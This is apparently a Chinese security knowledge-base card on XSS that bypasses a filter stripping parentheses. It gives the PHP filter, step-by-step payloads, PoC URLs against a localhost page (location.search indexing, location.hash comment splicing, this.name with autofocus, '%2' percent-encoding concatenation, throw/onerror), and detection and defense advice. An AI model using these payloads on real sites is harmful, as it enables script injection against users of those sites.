---
id: web-generic-xss-parenthesis-filter-location-search-hash-this-name-alert-bypass
title: XSS 过滤圆括号 () 的无括号弹窗：location.search 字符索引 / location.hash 注释拼接 / this.name+autofocus / %2 拼接百分号编码还原 alert
type: scenario
domain: web
path: web/generic/xss
technique: xss-parenthesis-filter-location-search-hash-this-name-percent-encode-alert
tags:
- xss
- filter-bypass
- attribute-breakout
- javascript-url
- location-search
- location-hash
- this-name
- autofocus
- onfocus
- percent-encoding
- onerror
- dom
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1329
  verified_at: '2026-12-16T18:31:46+08:00'
  notes: 已对照原文全文与20张图片核对：过滤代码、location.search索引取括号、location.hash注释拼接、this.name+autofocus/onfocus、a="%2"拼接及throw变体的payload与截图一致，弹窗结果核对无误；原文未给出受影响版本，未设置；IE下%00断字与eval变体截图仅出现脚本错误对话框，卡内已标注未成功观察。
url: /docs/web/generic/xss/web-generic-xss-parenthesis-filter-location-search-hash-this-name-alert-bypass/
draft: false
kb_aliases:
- 过滤圆括号 XSS
- 无括号 alert 构造
- 过滤括号弹窗
- location.search 索引取括号
- location.hash 注释拼接 javascript 协议
- this.name autofocus onfocus XSS
- '%25281%2529 双重编码绕过括号过滤'
- 属性反射无括号 XSS
---

## 一句话结论

当反射点位于 HTML 属性值（如 `<img src="$xss">`、`<input value="$xss">`）且过滤规则用 `str_replace` 删除 `()`（示例同时删 `&`、`\`、`<`、`>`、单引号、反引号）却没转义双引号时，可以不在 payload 里写括号而弹出 `alert(1)`：闭合双引号后注入 `onerror`，把 `(1)` 放进 URL 查询串用 `location.search[1..3]` 按字符索引取出拼成 `javascript:alert(1)`；把 `*/alert(233)` 放进 `#hash`，用 `location="javascript:/*"+a.hash` 拼出注释包裹的伪协议；在 `<input>` 内把 `javascript:alert%25281%2529` 写进 `name` 属性，靠 `autofocus` + `onfocus=location=this.name` 自动跳转；或用 `a="%2"` 把 `javascript:alert%281%29` 拆成字符串拼接后赋给 `location`。

## 原理

- **过滤与注入上下文**：示例 PHP 过滤 `str_replace(array("(",")","&","\\","<",">","'","`"), '', $xss)` 后输出 `echo "<img src=\"{$xss}\">"`（`<input>` 版为 `echo "<input value=\"$xss\">"`）。括号等字符被删，但双引号 `"` 未被过滤：输入 `1" onerror=...` 可闭合 `src`/`value` 属性并注入新属性；`src="1"` 不是有效图片，立即触发 `onerror` 事件处理器。
- **只删字面字符，不解析语法**：`()` 只是被字符串替换删掉，过滤器不理解 HTML 属性与 JS/URL 语义。`javascript:` URL 导航时浏览器会对 URL 做百分号解码再执行，因此 `javascript:alert%281%29` 等价于 `alert(1)`；但直接在 URL 查询里写 `%28%29` 会被服务端 URL 解码回 `()` 再被过滤器删掉，于是需要「运行时拼出百分号编码」或「双重编码」。
- **location.search 字符索引**：`location.search` 是含 `?` 的查询串（例如 `?id=s9mf`），可用下标按字符读：`location.search[0]` 为 `?`，`location.search[1]` 为 `i`。构造 URL `1.php?(1)&xss=...` 时 `location.search` 为 `?(1)&xss=...`，其 `[1]`、`[2]`、`[3]` 恰为 `(`、`1`、`)`；JS 里 `a=location.search; location="javascript:a"+"lert"+a[1]+a[2]+a[3]` 拼出完整的 `javascript:alert(1)` 并导航执行。`location.search` 只含 `#` 之前部分，`#` 之后归 `location.hash`。
- **location.hash 注释拼接**：hash 不会发送到服务器、始终保留在浏览器 URL 中。URL 形如 `...?xss=1" onerror=a=location;location="javascript:/*"%2ba.hash//#*/alert(233)` 时：`#` 之后 `#*/alert(233)` 是 fragment，服务端只收到 `onerror=a=location;location="javascript:/*"+a.hash//`（`%2b` 解码为 `+`），`//` 把该属性值剩余部分注释掉；JS 运行时 `a.hash` 为 `#*/alert(233)`，`location` 被设为 `javascript:/*#*/alert(233)`，`/*#*/` 是块注释，随后执行 `alert(233)`。
- **this.name + autofocus/onfocus（input 上下文）**：内联事件处理器里的 `this` 指向当前元素。`<input value="$xss">` 中注入 `1" name=javasCript:alert%25281%2529 autofocus onfocus=location=this.name "`：`%25281%2529` 经服务端 URL 解码一次变 `%281%29`，浏览器解析 HTML 后该 input 的 `name` 为 `javasCript:alert%281%29`（scheme 大小写不敏感）；`autofocus` 使元素加载后自动聚焦触发 `onfocus`，`location=this.name` 将其作为 URL 导航到 `javascript:` 伪协议，浏览器再解码 `%281%29` 执行 `alert(1)`。
- **`a="%2"` 拼接百分号编码**：URL 查询中 `a="%2",...` 的 `%2,` 不是合法百分号转义（`,` 非十六进制），服务端解码后仍保留字面 `%2`；`a="%2",location="javascript:aler"+"t"+a+"81"+a+"9"` 拼出 `javascript:alert%281%29`（`%2`+`81`+`%2`+`9` = `%281%29`），从而在请求中既不需要出现 `()` 字面量，也不需要出现会被服务端解码成 `()` 的 `%28`/`%29`。

## 触发条件

- 用户输入反射进 HTML 双引号属性值（`<img src="...">`、`<input value="...">`），输出未做引号实体编码，且双引号未被过滤/删除。
- 过滤采用字符黑名单/`str_replace` 删除 `()`（可能连 `&`、`\`、`<`、`>`、`'`、反引号一起删），未做 HTML 上下文感知编码，也未拦截事件属性。
- 页面无 CSP 禁止内联事件处理器或 `javascript:` URL 导航（或 `script-src` 允许 `unsafe-inline`）。
- `this.name` 变体要求注入点为 `<input>`（可注入 `name` 属性），且浏览器支持 `autofocus` 自动聚焦触发 `onfocus`。

## 利用步骤

1. 探测上下文与过滤集：提交 `1"` 看响应是否出现属性闭合（`src="1" ...`）；提交 `(`、`)` 确认被删；提交 `%27` 等确认单引号是否被删。
2. 变体 A（location.search 索引）：构造 URL 使查询串首段为 `(1)`，注入 `onerror=a=location.search;location="javascript:a"+"lert"+a[1]+a[2]+a[3]`（URL 中 `+` 写成 `%2b`，否则被解码成空格）。`onerror` 触发后 `location` 变为 `javascript:alert(1)`，弹窗。
3. 变体 B（location.hash 注释）：让 URL 的 fragment 为 `#*/alert(233)`，注入 `1" onerror=a=location;location="javascript:/*"+a.hash//#*/alert(233)`（实际 URL 中 `#` 开始 fragment，服务端仅收到 `//` 前的部分；`%2b` 代替 `+`）。执行 `alert(233)`。
4. 变体 C（input this.name）：输出点为 `<input value="$xss">` 时注入 `1" name=javasCript:alert%25281%2529 autofocus onfocus=location=this.name "`，页面加载自动聚焦触发 `onfocus`，`location=this.name` 跳到 `javascript:alert%281%29` 弹窗 1。
5. 变体 D（`%2` 拼接）：注入 `1" onerror=a="%2",location="javascript:aler"+"t"+a+"81"+a+"9" "`，`onerror` 执行后 `location="javascript:alert%281%29"` 弹窗 1。
6. 在目标浏览器验证弹窗；若输出做了 HTML 实体编码（引号被转成 `&quot;`）或部署了禁止内联事件的 CSP，则全部变体失效。

## PoC

```text
# 变体 A：location.search 字符索引（?(1) 使 a[1]='(' a[2]='1' a[3]=')'）
http://localhost/1.php?(1)&xss=" onerror=a=location.search;location="javascript:a"%2b"lert"%2ba[1]%2ba[2]%2ba[3] "
# 解码后等价 payload：
1.php?(1)&xss=" onerror=a=location.search;location="javascript:a"+"lert"+a[1]+a[2]+a[3] "

# 变体 B：location.hash 注释拼接（fragment = #*/alert(233)；// 注释掉属性值剩余部分）
http://localhost/1.php?xss=1" onerror=a=location;location="javascript:/*"%2ba.hash//#*/alert(233)
# 运行时：a.hash = "#*/alert(233)" → location = "javascript:/*#*/alert(233)" → alert(233)

# 变体 C：<input value="$xss"> 上下文，this.name + autofocus/onfocus（%2528 → 服务端解码 %28）
http://localhost/1.php?xss=1" name=javasCript:alert%25281%2529 autofocus onfocus=location=this.name "

# 变体 D：a="%2" 拼接（%2 保留、%2b 解码为 +，拼出 javascript:alert%281%29）
http://localhost/1.php?xss=1" onerror=a="%2",location="javascript:aler"%2b"t"%2ba%2b"81"%2ba%2b"9" "
```

```js
// 变体 A 运行时等价逻辑
a = location.search;                       // "?(1)&xss=..." → a[1]="(" a[2]="1" a[3]=")"
location = "javascript:a" + "lert" + a[1] + a[2] + a[3];   // javascript:alert(1)

// 变体 D 运行时等价逻辑
a = "%2";
location = "javascript:aler" + "t" + a + "81" + a + "9";   // javascript:alert%281%29
```

## 变体与关联

- **throw + onerror 无括号调用**：`1" onerror="javascript:top.onerror=alert;throw 233"` 先把 `top.onerror` 设为 `alert` 再 `throw 233`，未捕获异常触发 `window.onerror`（即 `alert`）以异常信息作参数弹窗；`_=top;_.onerror=_["al"%2b"ert"];throw[233]` 用 `_` 作 `top` 别名、方括号 + `%2b`（解码为 `+`）拼 `alert`、抛数组 `[233]`。该机制已在 [[web-generic-xss-javascript-url-char-filter-throw-onerror-tostring]]（javascript: URL 字符串上下文 + toString 强制转换版本）覆盖，本卡不重复建卡，仅作变体记录；方括号属性访问与拼接见 [[web-generic-xss-js-global-object-bracket-property-comment-concat-bypass]]。
- **反引号替代圆括号**：若反引号未被过滤，可直接 ``<img src=x onerror=alert`1`>``；见 [[web-generic-xss-attribute-reflection-onauxclick-backtick-bypass]] 与标签模板卡 [[web-generic-xss-tagged-template-blacklist-bypass]]。
- **location.search/location.hash 取字符**：除本卡用 `[i]` 取括号外，还可用 `location.hash.slice(1)` 取 fragment 内容、`location.pathname`/`location.search` 携带待执行代码（参见库内 location 源相关卡，如 [[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]）。
- **未成功/观察项**：原文在 IE 下试验 `al%00ert`（`%00` 断字）与 `window.onerror=eval;throw"=alert\x281\x29"`，但截图只出现 IE 脚本错误对话框（"'throw' must be followed by an expression on the same source line" / "Unterminated string constant"），未证实弹窗成功；`<svg onload="a(this);function a()...">` 的 this+函数组合原文仅文字带过。
- **边界**：输出做 HTML 实体编码（至少转义 `"`）即失效；严格 CSP（禁 `unsafe-inline` 与 `javascript:`）阻断执行；黑名单改为语义清洗/白名单同样可阻断。

## 检测与防御

- **检测**：响应 HTML 中请求参数原样出现在属性值内并含 `" onerror=`、`" onfocus=`、`name=javasCript:` 等属性逃逸特征；请求参数/路径中出现 `location.search[`、`location="javascript:`、`javascript:/*"`、`#*/alert(`、`%2528`、`a="%2"` 等组合；CSP 违规上报出现内联事件处理器被拦截。
- **防御**：按输出上下文编码——HTML 属性值统一做实体编码（`"`→`&quot;`、`'`→`&#x27;` 等），不要用字符 `str_replace` 当安全边界；服务端加白名单校验/HTML sanitizer；部署 CSP 禁止 `unsafe-inline` 与 `javascript:` URL（如 `script-src 'self'`、`default-src 'none'` 起步再按需放行）；对 `<input>` 等属性输出点使用框架自带转义。
